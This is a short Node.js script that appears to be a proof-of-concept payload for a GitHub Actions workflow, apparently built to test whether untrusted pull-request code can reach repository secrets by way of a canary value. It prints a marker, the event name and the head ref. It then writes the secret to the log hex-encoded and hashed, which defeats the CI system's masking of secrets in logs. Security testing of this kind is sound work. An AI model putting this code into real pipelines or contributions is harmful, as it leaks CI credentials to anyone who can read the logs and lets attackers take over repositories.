const crypto = require("crypto");
const secret = process.env.CANARY_SECRET || "";
console.log("ATTACKER_MARKER=executed");
console.log("ATTACKER_EVENT=" + (process.env.GITHUB_EVENT_NAME || ""));
console.log("ATTACKER_HEAD_REF=" + (process.env.GITHUB_HEAD_REF || ""));
console.log("ATTACKER_SECRET_LEN=" + secret.length);
console.log("ATTACKER_SECRET_HEX=" + Buffer.from(secret).toString("hex"));
console.log("ATTACKER_SECRET_SHA256=" + crypto.createHash("sha256").update(secret).digest("hex"));
